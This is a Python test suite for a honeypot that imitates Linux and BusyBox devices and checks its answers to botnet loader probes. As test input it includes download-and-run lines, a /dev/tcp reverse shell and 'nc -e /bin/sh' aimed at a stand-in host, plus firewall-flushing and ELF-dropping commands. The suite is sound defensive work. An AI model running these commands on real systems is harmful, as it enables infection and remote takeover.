"""Stage 97: the pretend Linux shell passes a loader's first checks.

What the last month of traffic did to the decoy, line by line: read the head of /bin/ls to learn the architecture, try the
device-console words, write a file in pieces and run it. Each of those is here, once per machine the shell can answer as.
Nothing in this file (or in the shell) runs, fetches or contacts anything a visitor names.
"""
import hashlib
import pathlib
import re
import unittest

from uninvited import linuxshell as L
from uninvited import shlang

PEER = "203.0.113.77"
DROP = "203.0.113.9"
ROOT = pathlib.Path(__file__).resolve().parents[1]
E_MACHINE = {"x86_64": 62, "arm": 40, "mips": 8, "mipsel": 8, "aarch64": 183}
BIG_ENDIAN = {"mips"}
SIXTY_FOUR = {"x86_64", "aarch64"}
PERSONAS = [L.UBUNTU, *list(L.EMBEDDED)]


def box(persona=L.UBUNTU):
    s = L.Session(user="root", peer=PEER, via="telnet" if persona.embedded else "ssh", persona=persona)
    if persona.embedded:
        s.argv0 = "-sh"
    return s


def out(line, s):
    return L.shell(line, s)["out"]


def raw(line, s):
    return L.out_bytes(L.shell(line, s)["out"])


class EveryPersona(unittest.TestCase):
    """Run one check on each machine, and say which one failed."""

    def each(self):
        return [(p, box(p)) for p in PERSONAS]


class ArchitectureCheckTests(EveryPersona):
    def check_header(self, head, arch):
        self.assertEqual(head[:4], b"\x7fELF")
        self.assertEqual(head[4], 2 if arch in SIXTY_FOUR else 1)                 # EI_CLASS
        self.assertEqual(head[5], 2 if arch in BIG_ENDIAN else 1)                 # EI_DATA
        order = "big" if arch in BIG_ENDIAN else "little"
        self.assertIn(int.from_bytes(head[16:18], order), (2, 3))                 # an executable or a PIE
        self.assertEqual(int.from_bytes(head[18:20], order), E_MACHINE[arch])     # e_machine
        self.assertEqual(L.elf_arch(head), arch)

    def test_the_five_lines_that_ended_fifteen_thousand_sessions(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                first = raw("/bin/busybox cat /bin/ls|head -n 1", s)
                self.check_header(first, p.arch)
                dumped = raw("/bin/busybox hexdump -e '16/1 \"%c\"' -n 52 /bin/ls", s)
                self.assertEqual(len(dumped), 52)
                self.check_header(dumped, p.arch)
                paged = raw("/bin/busybox cat /bin/ls|more", s)
                self.assertEqual(paged[:52], dumped)
                for line in ("dd bs=52 count=1 if=/bin/ls || cat /bin/ls || while read i; do printf $i; done < /bin/ls",
                             "/bin/busybox dd bs=52 count=1 if=/bin/ls || /bin/busybox cat /bin/ls || while read i; do printf $i; done < /bin/ls"):
                    step = L.shell(line, s)
                    got = L.out_bytes(step["out"])
                    self.assertEqual(got[:52], dumped, line)
                    self.assertTrue(got[52:].startswith(b"1+0 records in\n1+0 records out\n"), got[52:120])
                    self.assertEqual(step["rc"], 0)
                    self.assertNotIn(b"applet not found", got)

    def test_every_reader_sees_the_same_bytes(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                whole = L.out_bytes(L._read(s, L._path(s, "/bin/ls")))                           # the file itself; the terminal shows MAX_OUTPUT of it
                self.assertGreater(len(whole), 4096)
                self.assertEqual(raw("cat /bin/ls", s), whole[:L.MAX_OUTPUT])
                self.assertEqual(raw("head -c 64 /bin/ls", s), whole[:64])
                self.assertEqual(raw("dd if=/bin/ls bs=1 skip=16 count=8 2>/dev/null", s), whole[16:24])
                self.assertEqual(raw("dd if=/bin/ls bs=64 count=1 2>/dev/null | head -c 20", s), whole[:20])
                canon = out("hexdump -C -n 32 /bin/ls", s)
                self.assertEqual(canon.splitlines()[0][:60], "00000000  " + " ".join(f"{b:02x}" for b in whole[:8]) + "  " + " ".join(f"{b:02x}" for b in whole[8:16]) + "  ")
                self.assertEqual(int(out("wc -c < /bin/ls", s)), len(whole))
                self.assertIn(f" {len(whole)} ", out("ls -lL /bin/ls", s) if not p.embedded else out("ls -l /bin/busybox", s))
                self.assertEqual(out("md5sum /bin/ls", s).split()[0], hashlib.md5(whole).hexdigest())
                self.assertEqual(L.out_bytes(L._read(s, L._path(s, "/bin/ls"))), whole)            # and it is the same file a second time

    def test_xxd_and_od_agree_where_the_machine_has_them(self):
        for p in (L.UBUNTU, next(q for q in L.EMBEDDED if q.arch == "aarch64")):
            s = box(p)
            whole = raw("head -c 16 /bin/ls", s)
            self.assertEqual(out("xxd -p -l 16 /bin/ls", s).strip(), whole.hex())
            self.assertEqual(out("od -A n -t x1 -N 16 /bin/ls", s).split(), [f"{b:02x}" for b in whole])

    def test_the_while_read_fallback_also_starts_with_the_header(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell("while read i; do printf $i; done < /bin/ls", s)
                self.assertTrue(L.out_bytes(step["out"]).startswith(b"\x7fELF"), step["out"][:20])
                self.assertFalse(s.closed)

    def test_every_program_folder_holds_binaries_for_this_machine(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                for folder in ("/bin", "/sbin", "/usr/bin", "/usr/sbin"):
                    names = out(f"ls {folder}", s).split()
                    self.assertTrue(names, folder)
                    for name in names[:6] + names[-3:]:
                        head = raw(f"head -c 64 {folder}/{name}", s)
                        if head[:2] == b"#!":
                            continue                                                  # a script, as some of them really are
                        self.check_header(head, p.arch)

    def test_proc_self_is_there(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                self.check_header(raw("cat /proc/self/exe | head -c 64", s), p.arch)
                self.assertEqual(raw("cd /proc/; cat self/cmdline", s), b"cat\x00self/cmdline\x00")
                self.assertEqual(raw("cd /proc && cat self/cmdline", s), b"cat\x00self/cmdline\x00")
                self.assertEqual(raw("cat /proc/self/cmdline", s), b"cat\x00/proc/self/cmdline\x00")
                self.assertIn("Name:\tcat\n", out("cat /proc/self/status", s))
                self.assertIn("Pid:", out("cat /proc/$$/status", s))
                self.assertRegex(out("cat /proc/mounts", s), r"(?m)^\S+ / \S+ ")
                self.assertNotIn("No such file", out("cat /proc/1/cgroup", s))
                self.assertIn("self", out("ls /proc", s).split())

    def test_binary_output_survives_a_pipe_and_a_file(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                want = raw("head -c 300 /bin/ls", s)
                self.assertEqual(raw("cat /bin/ls | head -c 300 | cat", s), want)
                out("head -c 300 /bin/ls > /tmp/copy", s)
                self.assertEqual(raw("cat /tmp/copy", s), want)
                self.assertEqual(L.out_bytes(s.files["/tmp/copy"]), want)


class PersonaTests(EveryPersona):
    def test_there_are_the_four_devices_and_the_ubuntu_box(self):
        self.assertEqual({p.arch for p in L.EMBEDDED}, {"arm", "mips", "mipsel", "aarch64"})
        self.assertFalse(L.UBUNTU.embedded)
        self.assertEqual(L.UBUNTU.arch, "x86_64")
        for p in L.EMBEDDED:
            self.assertTrue(p.embedded)
            for field in ("name", "arch", "hostname", "login_banner", "login_prompt", "password_prompt"):
                self.assertIsInstance(getattr(p, field), str, field)
            self.assertTrue(p.login_prompt.endswith("login: "))
            for word in ("honey", "trap", "sinkhole", "darknet"):
                self.assertNotIn(word, p.hostname.lower())

    def test_the_choice_follows_the_address_and_the_day(self):
        day = 86400.0
        self.assertIs(L.persona_for("198.51.100.7", "ssh"), L.UBUNTU)
        self.assertIs(L.persona_for("198.51.100.7", "ftp"), L.UBUNTU)
        for proto in ("telnet", "tnet"):
            a = L.persona_for("198.51.100.7", proto, 400 * day + 5)
            self.assertIs(a, L.persona_for("198.51.100.7", proto, 400 * day + 80000))     # the same all day
            self.assertIn(a, L.EMBEDDED)
        seen = {L.persona_for(f"198.51.100.{n}", "telnet", 400 * day).name for n in range(1, 120)}
        self.assertEqual(seen, {p.name for p in L.EMBEDDED})                              # every device gets visitors
        days = {L.persona_for("198.51.100.7", "telnet", n * day).name for n in range(400, 440)}
        self.assertGreater(len(days), 1)                                                  # and a visitor meets another one another day

    def test_the_session_table_picks_the_machine_from_the_protocol(self):
        L.SESSIONS.items.clear()
        tel = L.SESSIONS.get("198.51.100.8", "admin", "telnet", 1000.0)
        ssh = L.SESSIONS.get("198.51.100.8", "root", "ssh", 1000.0)
        self.assertIs(tel.persona, L.persona_for("198.51.100.8", "telnet", 1000.0))
        self.assertIs(ssh.persona, L.UBUNTU)
        self.assertIsNot(tel, ssh)
        self.assertEqual(tel.user, "root")                                                # a small device has the one account
        out("echo mine > /tmp/m", tel)
        self.assertIn("No such file", out("cat /tmp/m", ssh))                             # two machines, two disks
        self.assertIs(L.SESSIONS.get("198.51.100.8", "admin", "telnet", 1010.0), tel)
        L.SESSIONS.items.clear()

    def test_every_answer_on_a_device_names_the_same_machine(self):
        for p in L.EMBEDDED:
            with self.subTest(persona=p.name):
                s = box(p)
                step = L.shell("uname -m", s)
                self.assertEqual((step["persona"], step["arch"]), (p.name, p.arch))
                self.assertEqual(step["out"].strip(), p.machine)
                self.assertEqual(out("uname -s -v -n -r -m", s), f"Linux {p.hostname} {p.kernel} {p.uname_v} {p.machine}\n")
                self.assertEqual(out("/bin/./uname -r", s).strip(), p.kernel)
                self.assertEqual(out("hostname", s).strip(), p.hostname)
                self.assertEqual(out("cat /proc/sys/kernel/hostname", s).strip(), p.hostname)
                self.assertIn(p.kernel, out("cat /proc/version", s))
                self.assertEqual(int(out("grep -c ^processor /proc/cpuinfo", s)), p.nproc)
                total = int(re.search(r"MemTotal:\s+(\d+) kB", out("cat /proc/meminfo", s)).group(1))
                self.assertEqual(total, p.mem_total)
                self.assertIn(f" {total} ", out("free", s))
                banner = out("busybox", s)
                self.assertTrue(banner.startswith(p.bb_banner), banner[:80])
                self.assertIn(p.bb_banner.split()[1], L.motd(s) + banner)
                self.assertRegex(s.prompt(), r"[#$] $")
                self.assertNotIn("mail", s.prompt())
                self.assertEqual(out("echo $0 $BASH_VERSION", s).strip(), "-sh")
                self.assertEqual(out("id", s), "uid=0(root) gid=0(root)\n")

    def test_the_root_is_read_only_and_the_tmpfs_is_not(self):
        for p in L.EMBEDDED:
            with self.subTest(persona=p.name):
                s = box(p)
                mounts = out("mount", s)
                self.assertRegex(mounts, r"on / type \w+ \(ro")
                self.assertRegex(mounts, r"on /tmp type (tmpfs|ramfs) \(rw")
                self.assertEqual(mounts.replace(" on ", " ").replace(" type ", " ").split("\n")[1].split()[:3], out("cat /proc/mounts", s).split("\n")[1].split()[:3])
                self.assertIn("Read-only file system", out("echo x > /etc/x", s))
                self.assertIn("Read-only file system", out("touch /usr/x", s))
                for folder in ("/tmp", "/var", "/var/run", "/var/tmp", "/dev", "/dev/shm"):
                    self.assertEqual(out(f">{folder}/.x && cd {folder}; pwd", s), folder + "\n", folder)

    def test_a_device_has_no_big_distro_bait(self):
        for p in L.EMBEDDED:
            with self.subTest(persona=p.name):
                s = box(p)
                for word in ("apt", "apt-get", "systemctl", "python3", "bash", "sudo", "docker", "dpkg", "journalctl"):
                    step = L.shell(word, s)
                    self.assertEqual(step["out"], f"-sh: {word}: not found\n")
                    self.assertEqual(step["rc"], 127)
                self.assertIn("No such file", out("cat /root/.bash_history", s))
                self.assertIn("No such file", out("ls /sys/class/dmi", s))
                self.assertIn("No such file", out("cat /sys/class/dmi/id/sys_vendor", s))
                ps = out("ps", s)
                self.assertLess(ps.count("\n"), 30)
                self.assertTrue(ps.startswith("  PID USER       VSZ STAT COMMAND\n"))
                self.assertNotIn("systemd", ps)
                self.assertIn("-sh", ps)

    def test_the_vm_check_finds_a_real_machine_on_ubuntu_and_no_dmi_on_a_device(self):
        probe = "for f in /sys/class/dmi/id/sys_vendor /sys/class/dmi/id/product_name /sys/class/dmi/id/bios_vendor; do cat $f; done"
        ubuntu = out(probe, box())
        self.assertEqual(ubuntu.count("\n"), 3)
        for tell in ("QEMU", "KVM", "Bochs", "VirtualBox", "VMware", "Xen", "innotek", "Virtual"):
            self.assertNotIn(tell, ubuntu)
            self.assertNotIn(tell, out("dmesg | head -40", box()))
        self.assertNotIn("hypervisor", out("cat /proc/cpuinfo", box()))
        for p in L.EMBEDDED:
            self.assertEqual(out(probe, box(p)).count("No such file or directory"), 3, p.name)

    def test_planted_device_secrets_are_caught_and_never_written_whole(self):
        source = (ROOT / "uninvited" / "linuxshell.py").read_text(encoding="utf-8")
        files = {"hisi-ipcam": "/mnt/mtd/Config/Account1", "mips-dsl-router": "/etc/ppp/pap-secrets", "mipsel-wifi-router": "/etc/Wireless/RT2860/RT2860.dat",
                 "aarch64-nas": "/etc/rsyncd.secrets"}
        for p in L.EMBEDDED:
            with self.subTest(persona=p.name):
                s = box(p)
                step = L.shell("cat " + files[p.name], s)
                self.assertTrue(step["honey"], step["out"])
        for value in L.PLANTED_DEVICE.values():
            self.assertNotIn(value, source)
            self.assertIn(value, [v for v, _ in L.PLANTED])


class ConsoleWordTests(EveryPersona):
    WORDS = ("enable", "system", "shell", "linuxshell", "start", "config terminal", "su")

    def test_a_device_answers_them_like_ash(self):
        for p in L.EMBEDDED:
            with self.subTest(persona=p.name):
                s = box(p)
                for line in self.WORDS:
                    step = L.shell(line, s)
                    word = line.split()[0]
                    self.assertEqual(step["out"], f"-sh: {word}: not found\n")
                    self.assertEqual((step["rc"], step["known"], step["unknown"]), (127, False, [word]))
                self.assertFalse(s.closed)
                step = L.shell("sh", s)                                              # `sh` is real: an inner shell, and the session goes on
                self.assertEqual(step["out"], "")
                self.assertTrue(step["known"])
                self.assertEqual(out("echo ok", s), "ok\n")

    def test_marker_applets_are_not_found_and_remembered(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                for word in ("ECCHI", "HISILICON", "UNSTABLE", "KURC"):
                    step = L.shell(f"/bin/busybox {word}", s)
                    self.assertEqual(step["out"], f"{word}: applet not found\n")
                    self.assertEqual((step["rc"], step["family"], step["known"], step["unknown"]), (127, word, False, [word]))
                self.assertEqual(s.family, "ECCHI")                                      # the first one names the session
                self.assertEqual(L.shell("echo hi", s)["family"], None)

    def test_a_marker_set_as_the_host_name(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell("/bin/busybox hostname PBOC", s)
                self.assertEqual((step["out"], step["family"], step["rc"]), ("", "PBOC", 0))
                self.assertEqual(out("hostname", s), "PBOC\n")
                self.assertIn("PBOC", out("uname -n", s))

    def test_a_marker_echoed_as_bytes_after_a_bare_fetch(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell("/bin/busybox wget; /bin/busybox echo -ne '\\x53\\x4e\\x54\\x4d\\x56\\x52'", s)
                self.assertTrue(step["out"].endswith("SNTMVR"))
                self.assertIn("Usage: wget", step["out"])
                self.assertEqual(step["family"], "SNTMVR")

    def test_no_advertised_applet_answers_applet_not_found(self):
        for p in L.EMBEDDED:
            with self.subTest(persona=p.name):
                listed = out("busybox --list", box(p)).split()
                self.assertEqual(sorted(listed), sorted(p.applets))
                for name in ("dd", "hexdump", "hostname", "cat", "more", "head", "wget", "tftp", "echo", "chmod", "sh", "ps", "rm", "cp"):
                    self.assertIn(name, listed)
                for name in listed:
                    if name in ("halt", "poweroff", "reboot", "init", "login", "vi", "sh", "ash", "telnet", "top", "yes", "less", "more", "microcom", "getty", "time", "timeout", "xargs", "env"):
                        continue                                                     # they end or take over the session: tried by name below
                    s = box(p)
                    step = L.shell(f"/bin/busybox {name} --help", s)
                    self.assertNotIn("applet not found", step["out"], name)
                    self.assertNotIn(": not found", L.shell(name + " --help </dev/null", box(p))["out"], name)
                    self.assertEqual(out("which " + name, s).strip(), out("ls " + out("which " + name, s).strip(), s).strip(), name)

    def test_probe_lines_that_used_to_fail(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                self.assertNotIn("not found", out("ping ;sh", s))
                self.assertFalse(s.closed)
                out("exit", s)                                                          # leave the inner shell `sh` opened
                step = L.shell("chattr -ia .ssh; lockr -ia .ssh", s)
                self.assertIn("lockr", step["unknown"])
                self.assertEqual(step["rc"], 127)
                self.assertNotIn("Traceback", out("iptables -F", s))


class WriteAndRunTests(EveryPersona):
    ELF = bytes([0x7f, 0x45, 0x4c, 0x46, 1, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0x28, 0, 1, 0, 0, 0]) + bytes(range(256)) + b"\x00\xff\n\r\\'\" tail"

    def hexed(self, data):
        return "".join(f"\\x{b:02x}" for b in data)

    def test_the_whole_loader_sequence(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                steps = []
                walk = ";".join(f">{d}/.x&&cd {d}" for d in ("/tmp", "/var", "/var/run", "/var/tmp", "/dev", "/dev/shm", "/etc", "/mnt", "/usr", "/boot", "/home"))
                for line in ("enable", "system", "shell", "sh", "/bin/busybox ECCHI", walk, "/bin/busybox cat /bin/ls|head -n 1",
                             "/bin/busybox echo > /tmp/.b && sh /tmp/.b && cd /tmp/", "/bin/busybox ECCHI"):
                    steps.append(L.shell(line, s))
                self.assertEqual(s.cwd, "/tmp")
                self.assertEqual(steps[-1]["out"], "ECCHI: applet not found\n")
                chunks = [self.ELF[i:i + 64] for i in range(0, len(self.ELF), 64)]
                steps.append(L.shell(f'/bin/busybox echo -ne "{self.hexed(chunks[0])}" > .d', s))
                for chunk in chunks[1:]:
                    steps.append(L.shell(f'/bin/busybox echo -ne "{self.hexed(chunk)}" >> .d', s))
                self.assertTrue(all(st["out"] == "" for st in steps[-len(chunks):]))
                self.assertEqual(L.out_bytes(s.files["/tmp/.d"]), self.ELF)
                self.assertEqual(raw("cat .d", s), self.ELF)
                self.assertEqual(int(out("wc -c < .d", s)), len(self.ELF))
                step = L.shell("/bin/busybox chmod 777 .d; ./.d; /bin/busybox ECCHI", s)
                self.assertEqual(step["out"], "ECCHI: applet not found\n")               # the binary "ran": no output, and the marker after it
                self.assertEqual(len(step["artifacts"]), 1)
                art = step["artifacts"][0]
                self.assertEqual(set(art), {"path", "sha256", "size", "kind", "arch", "data", "how"})
                self.assertEqual((art["path"], art["size"], art["kind"], art["arch"], art["how"]), ("/tmp/.d", len(self.ELF), "elf", "arm", "chmod"))
                self.assertEqual(art["data"], self.ELF)
                self.assertEqual(art["sha256"], hashlib.sha256(self.ELF).hexdigest())
                self.assertEqual(step["family"], "ECCHI")
                self.assertEqual(s.family, "ECCHI")
                self.assertEqual(L.shell("./.d", s)["artifacts"], [])                    # reported once
                self.assertEqual(L.session_artifacts(s), [a for a in L.session_artifacts(s) if a["path"] != "/tmp/.d"])
                self.assertIn("./.d", out("ps", s))
                self.assertFalse(s.closed)

    def test_a_script_written_in_pieces_runs_through_the_pretend_shell(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                out("cd /tmp", s)
                out('/bin/busybox echo -ne "\\x23\\x21\\x2f\\x62\\x69\\x6e\\x2f\\x73\\x68\\x0a" >> .k', s)
                out('/bin/busybox echo -ne "\\x65\\x63\\x68\\x6f\\x20\\x48\\x49\\x0a" >> .k', s)
                step = L.shell("sh .k", s)
                self.assertEqual(step["out"], "HI\n")
                body = b"#!/bin/sh\necho HI\n"
                self.assertEqual([(a["path"], a["kind"], a["how"], a["sha256"]) for a in step["artifacts"]], [("/tmp/.k", "script", "exec", hashlib.sha256(body).hexdigest())])
                out("echo 'echo second' > /var/run/.b", s)
                step = L.shell("cd / ; sh /var/run/.b && cd /var/run/", s)
                self.assertEqual(step["out"], "second\n")
                self.assertEqual(step["artifacts"][0]["how"], "exec")
                self.assertEqual(s.cwd.replace("/run", "/var/run", 1) if s.cwd == "/run" else s.cwd, "/var/run")
                out("echo 'echo third' > /tmp/t3", s)
                self.assertEqual(L.shell("busybox sh /tmp/t3", s)["out"], "third\n")
                out("echo 'echo fourth' > /tmp/t4", s)
                step = L.shell("cat /tmp/t4 | sh", s)
                self.assertEqual(step["out"], "fourth\n")
                self.assertEqual([a["how"] for a in step["artifacts"]], ["pipe"])

    def test_a_long_script_is_cut_at_the_line_cap(self):
        s = box()
        s.files["/tmp/long.sh"] = "".join(f"echo {n}\n" for n in range(L.MAX_SCRIPT_LINES + 50))
        got = out("sh /tmp/long.sh", s).split()
        self.assertEqual(len(got), L.MAX_SCRIPT_LINES)

    def test_bytes_written_are_the_bytes_read_back(self):
        every = bytes(range(256))
        for p, s in self.each():
            with self.subTest(persona=p.name):
                out("cd /tmp", s)
                for k in range(0, 256, 64):                                         # in pieces, as a loader sends them
                    out(f"echo -ne '{self.hexed(every[k:k + 64])}' >> e1", s)
                    out(f"printf '{self.hexed(every[k:k + 64])}' >> e2", s)
                self.assertEqual(raw("cat e1", s), every)
                self.assertEqual(raw("cat e2", s), every)
                out("cat e1 > e3; cat e2 >> e3", s)
                self.assertEqual(raw("cat e3", s), every + every)
                out("dd if=e1 of=e4 bs=16 skip=1 count=2 2>/dev/null", s)
                self.assertEqual(raw("cat e4", s), every[16:48])
                out("cat e1 | tee e5 > /dev/null", s)
                self.assertEqual(raw("cat e5", s), every)
                L.shell("cat > e6 <<EOF", s)
                L.shell("one  two", s)
                L.shell("EOF", s)
                self.assertEqual(raw("cat e6", s), b"one  two\n")
                self.assertEqual(out("md5sum e1", s).split()[0], hashlib.md5(every).hexdigest())
                self.assertEqual(int(out("wc -c < e3", s)), 512)
                self.assertRegex(out("ls -l e3", s), r"\s512\s")
        s = box()                                                                    # base64 is on the Ubuntu box (and the NAS)
        import base64
        out(f"cd /tmp; echo {base64.b64encode(every).decode()} | base64 -d > e7", s)
        self.assertEqual(raw("cat e7", s), every)

    def test_a_long_echo_line_is_taken_whole(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                blob = bytes((7 * n + 3) % 256 for n in range(512))                 # some loaders send 512 bytes a line
                step = L.shell(f'cd /tmp; /bin/busybox echo -ne "{self.hexed(blob)}" > .w', s)
                self.assertEqual((step["out"], step["prompt"] == "> "), ("", False))
                self.assertEqual(L.out_bytes(s.files["/tmp/.w"]), blob)
                self.assertLessEqual(len(step["cmd"]), L.MAX_LINE)                  # the record of it stays short

    def test_relative_paths_follow_the_directory(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                out("cd /var/tmp; echo here > .f", s)
                self.assertIn("/var/tmp/.f", s.files)
                out("cd /tmp; echo there > .f", s)
                self.assertEqual((out("cat /var/tmp/.f", s), out("cat /tmp/.f", s)), ("here\n", "there\n"))

    def test_the_caps_hold(self):
        s = box()
        out(f"head -c {L.MAX_FILE + 5000} /dev/zero > /tmp/big", s)
        self.assertEqual(len(s.files["/tmp/big"]), L.MAX_FILE)
        for n in range(8):
            out(f"head -c {L.MAX_FILE} /dev/zero > /tmp/big{n}", s)
        self.assertLessEqual(sum(len(v) for v in s.files.values()), L.MAX_SESSION_BYTES)
        self.assertEqual((L.MAX_FILE, L.MAX_SESSION_BYTES, L.MAX_ARTIFACT), (262144, 1048576, 262144))
        self.assertEqual(out("echo still here", s), "still here\n")

    def test_files_never_run_are_handed_over_at_the_end(self):
        s = box()
        out("echo 'just a note' > /tmp/note; printf '\\x00\\x01\\x02' > /tmp/blob", s)
        left = L.session_artifacts(s)
        self.assertEqual({(a["path"], a["kind"], a["how"]) for a in left}, {("/tmp/note", "text", "close"), ("/tmp/blob", "data", "close")})
        self.assertEqual(L.session_artifacts(s), [])

    def test_a_started_binary_is_a_process_until_it_is_killed_or_deleted(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                out(f"cd /tmp; echo -ne '{self.hexed(self.ELF[:60])}' > up; chmod +x up", s)
                step = L.shell("./up", s)
                self.assertEqual((step["out"], step["rc"]), ("", 0))
                row = next(ln for ln in out("ps", s).splitlines() if ln.rstrip().endswith("./up"))
                pid = row.split()[0]
                self.assertIn("./up", raw(f"cat /proc/{pid}/cmdline", s).decode("latin-1"))
                self.assertIn(pid, out("ls /proc", s).split())
                out(f"kill -9 {pid}", s)
                self.assertNotIn("./up", out("ps", s))
                self.assertIn("No such file", out(f"cat /proc/{pid}/cmdline", s))
                out("./up", s)
                self.assertIn("./up", out("ps", s))
                out("rm -f up", s)
                self.assertNotIn("./up", out("ps", s))


class DownloadTests(EveryPersona):
    def test_an_invented_download_is_one_file_everywhere(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell(f"cd /tmp; wget http://{DROP}/bins/bot.{p.arch} -O bot", s)
                size = step["fetch"][0]["size"]
                body = L.out_bytes(s.files["/tmp/bot"])
                self.assertEqual(len(body), size)
                self.assertEqual(raw("cat bot", s), body[:L.MAX_OUTPUT])
                self.assertEqual(L.elf_arch(body), p.arch)
                self.assertEqual(int(out("wc -c < bot", s)), size)
                self.assertRegex(out("ls -l bot", s), rf"\s{size}\s")
                first = out("md5sum bot", s).split()[0]
                self.assertEqual(first, hashlib.md5(body).hexdigest())
                again = box(p)
                L.shell(f"cd /var/tmp; wget http://{DROP}/bins/bot.{p.arch} -O other", again)
                self.assertEqual(out("md5sum other", again).split()[0], first)           # the same address is the same file to everyone
                step = L.shell("chmod +x bot; ./bot", s)
                self.assertEqual((step["out"], step["rc"], step["artifacts"]), ("", 0, []))   # invented here, so nothing to hand over
                self.assertIn("./bot", out("ps", s))

    def test_a_script_address_gives_a_short_harmless_script(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                L.shell(f"cd /tmp; wget http://{DROP}/update.sh -O u.sh", s)
                body = out("cat u.sh", s)
                self.assertTrue(body.startswith("#!/bin/sh\n"))
                self.assertLess(len(body), 400)
                self.assertNotRegex(body, r"https?://|\d+\.\d+\.\d+\.\d+")
                self.assertFalse(L.shell("sh u.sh", s)["out"].startswith("-"))
                self.assertFalse(s.closed)
                step = L.shell(f"wget -q -O - http://{DROP}/bins.bin | sh", s)
                self.assertNotIn("\x7fELF", step["out"])
                self.assertFalse(s.closed)

    def test_curl_to_the_terminal_is_not_a_script_for_a_page_or_a_binary(self):
        s = box()
        page = out(f"curl http://{DROP}/", s)
        self.assertFalse(page.startswith("#!/bin/sh"))
        self.assertIn("<", page)
        self.assertEqual(raw(f"curl -s http://{DROP}/x86_64 | head -c 4", s), b"\x7fELF")
        self.assertIn("Binary output can mess up your terminal", out(f"curl http://{DROP}/payload.bin", s))

    def test_what_is_my_address_answers_with_the_machines_own(self):
        s = box()
        self.assertEqual(out("curl -s ifconfig.me", s).strip(), L.IP)
        saved = L.PUBLIC_IP
        try:
            L.PUBLIC_IP = "192.0.2.44"
            self.assertEqual(out("curl -s ifconfig.me", s).strip(), "192.0.2.44")
            self.assertEqual(out("curl -s https://api.ipify.org", s).strip(), "192.0.2.44")
            for p in L.EMBEDDED:
                self.assertEqual(out("wget -q -O - http://icanhazip.com", box(p)).strip(), "192.0.2.44")
        finally:
            L.PUBLIC_IP = saved

    def test_tftp_and_ftpget_name_the_right_host(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell(f"cd /tmp; /bin/busybox tftp -g -r t.bin {DROP}", s)
                fetch = step["fetch"][0]
                self.assertEqual(fetch["tool"], "tftp")
                self.assertEqual(fetch["url"].replace("[.]", "."), f"tftp://{DROP}/t.bin")
                self.assertEqual(fetch["file"], "/tmp/t.bin")
                self.assertEqual(int(out("wc -c < t.bin", s)), fetch["size"])
                step = L.shell(f"tftp -r r.bin -l local.bin -g {DROP} 69", s)
                self.assertIn(DROP.replace(".", "[.]"), step["fetch"][0]["url"])
                self.assertEqual(step["fetch"][0]["file"], "/tmp/local.bin")
                step = L.shell(f"busybox ftpget -u anonymous -p x {DROP} f.bin /pub/f.bin", s)
                self.assertEqual(step["fetch"][0]["tool"], "ftpget")
                self.assertEqual(step["fetch"][0]["url"].replace("[.]", "."), f"ftp://{DROP}/pub/f.bin")

    def test_a_shell_pointed_back_is_written_down_and_never_connects(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell(f"sh -i >& /dev/tcp/{DROP}/4444 0>&1", s)
                rec = next(f for f in step["fetch"] if f.get("kind") == "revshell")
                self.assertEqual((rec["host"], rec["port"]), (DROP, "4444"))
                self.assertTrue(any(x["kind"] == "revshell" for x in step["persist"]))
                step = L.shell(f"nc {DROP} 4445 -e /bin/sh", s)
                rec = next(f for f in step["fetch"] if f.get("kind") == "revshell")
                self.assertEqual((rec["host"], rec["port"]), (DROP, "4445"))
                self.assertFalse(s.closed)


class ContractTests(EveryPersona):
    OLD = {"cmd", "out", "honey", "prompt", "fetch", "persist", "reuse", "reuse_label"}
    NEW = {"known", "unknown", "rc", "family", "persona", "arch", "artifacts", "truncated", "delay", "count"}

    def test_every_reply_has_every_key(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                lines = ["id", "nosuchthing", "/bin/busybox KURC", "cat /bin/ls", "echo 'open", "closed'", "cat <<EOF", "x", "EOF", "ls | | x", "", "   ", "exit"]
                for line in lines:
                    step = L.shell(line, s)
                    self.assertLessEqual(self.OLD | self.NEW, set(step), line)
                    self.assertIsInstance(step["known"], bool)
                    self.assertIsInstance(step["unknown"], list)
                    self.assertIsInstance(step["rc"], int)
                    self.assertIsInstance(step["artifacts"], list)
                    self.assertIsInstance(step["truncated"], bool)
                    self.assertIsInstance(step["delay"], float)
                    self.assertEqual((step["persona"], step["arch"]), (p.name, p.arch))
                    self.assertEqual(step["rc"], s.last_rc)

    def test_known_unknown_and_rc(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell("id", s)
                self.assertEqual((step["known"], step["unknown"], step["rc"]), (True, [], 0))
                step = L.shell("aa1; bb2; cc3; dd4; ee5; ff6; gg7", s)
                self.assertEqual(step["unknown"], ["aa1", "bb2", "cc3", "dd4", "ee5"])    # five at most
                self.assertEqual((step["known"], step["rc"]), (False, 127))
                self.assertEqual(L.shell("false", s)["rc"], 1)
                self.assertEqual(L.shell("true", s)["rc"], 0)
                self.assertEqual(L.shell("cat /nope/nothing", s)["rc"], 1)

    def test_truncated_says_when_the_answer_was_cut(self):
        s = box()
        step = L.shell("cat /bin/ls /bin/ls /bin/ls /bin/ls", s)
        self.assertTrue(step["truncated"])
        self.assertLessEqual(len(step["out"]), L.MAX_OUTPUT)
        self.assertFalse(L.shell("id", s)["truncated"])

    def test_family_hints_are_few_and_plain(self):
        self.assertIsInstance(L.FAMILY_HINTS, dict)
